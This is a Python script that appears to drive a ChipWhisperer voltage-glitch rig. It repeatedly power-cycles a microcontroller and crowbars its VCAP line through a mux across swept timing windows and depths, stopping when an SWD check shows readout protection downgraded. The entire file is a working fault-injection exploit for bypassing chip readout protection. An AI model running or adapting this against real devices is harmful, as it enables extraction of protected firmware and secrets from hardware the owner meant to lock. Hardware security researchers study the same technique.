#!/usr/bin/env python
"""run_mux_land.py - downgrade on the mux rig with the external feed REMOVED.

External VNORMAL lead pulled -> VCAP back on the internal LDO -> VCAP now drops to
0 on power-off (scope-confirmed) -> clean POR -> option bytes re-read -> glitchable
again. Glitch path is now CW SMA -> mux select -> X0(GND) -> 10R -> VCAP (crowbar
THROUGH the mux). Window back to ~133000 (LDO ramp). EN on tio4 held enabled (low).

Loops the proven window across several depths; power-cycle reset; SWD-open oracle.
Stops on first downgrade.

Env: ML_EXT_MIN(132800) ML_EXT_MAX(133700) ML_DEPTHS(11,18,25,35) ML_OFF_MS(200)
     ML_PASSES(6) ML_SETTLE_MS(40)
"""
import os, time
import chipwhisperer as cw
import fpb_jg_dump as F
from fpb_jg_dump import swd_try, rdp_of

EXT_MIN = int(os.environ.get('ML_EXT_MIN', 132800))
EXT_MAX = int(os.environ.get('ML_EXT_MAX', 133700))
DEPTHS  = [int(x) for x in os.environ.get('ML_DEPTHS', '11,18,25,35').split(',')]
OFF     = float(os.environ.get('ML_OFF_MS', 200)) / 1000.0
PASSES  = int(os.environ.get('ML_PASSES', 6))
SETTLE  = float(os.environ.get('ML_SETTLE_MS', 40)) / 1000.0


def main():
    print(f'[.] run_mux_land  window {EXT_MIN}-{EXT_MAX}  depths={DEPTHS} '
          f'passes={PASSES}', flush=True)
    scope = cw.scope(); scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked:
            break
        time.sleep(0.2)
    try:
        scope.clock.adc_src = 'clkgen_x1'; scope.clock.reset_adc()
        time.sleep(0.3); scope.adc.timeout = 0.5
    except Exception:
        pass
    scope.adc.samples = 24400; scope.adc.offset = 0
    scope.adc.basic_mode = 'rising_edge'; scope.adc.decimate = 10
    g = scope.glitch
    g.clk_src = 'clkgen'; g.output = 'enable_only'; g.trigger_src = 'ext_single'
    g.width = 40; g.offset = -45
    scope.io.glitch_lp = True; scope.io.glitch_hp = False
    scope.trigger.triggers = 'tio3'; scope.io.tio3 = 'high_z'    # VDD-rise anchor
    scope.io.tio1 = True                                         # BOOT0 high
    scope.io.tio2 = 'high_z'
    scope.io.tio4 = 'gpio_low'                                   # mux EN enabled
    scope.io.target_pwr = True; time.sleep(0.3)

    exts = list(range(EXT_MIN, EXT_MAX + 1))
    shot = 0; ntrig = 0
    for depth in DEPTHS:
        g.repeat = depth
        print(f'[.] depth={depth} ...', flush=True)
        for _p in range(PASSES):
            for ext in exts:
                shot += 1
                scope.io.target_pwr = False; time.sleep(OFF)
                g.ext_offset = ext; scope.arm(); scope.io.target_pwr = True
                try:
                    if not scope.capture():
                        ntrig += 1
                except Exception:
                    pass
                time.sleep(SETTLE)
                rdp = None
                if swd_try() is not None:
                    try:
                        rdp = rdp_of()
                    except Exception:
                        rdp = None
                if rdp == 0xff:
                    print(f'\n[+++] DOWNGRADE LANDED  depth={depth} ext={ext} '
                          f'({ext/100:.2f}us) shot#{shot} trig={ntrig}\n', flush=True)
                    try: os.system("spd-say 'downgrade landed' 2>/dev/null &")
                    except Exception: pass
                    scope.io.glitch_lp = False
                    scope.io.target_pwr = True       # hold state
                    return
                if shot % 100 == 0:
                    print(f'    ...{shot} shots trig={ntrig} (depth={depth} ext~{ext})',
                          flush=True)
    print(f'[=] done: {shot} shots, {ntrig} fired, NO downgrade.', flush=True)
    scope.io.glitch_lp = False; scope.io.target_pwr = False
    try: scope.dis()
    except Exception: pass


if __name__ == '__main__':
    main()
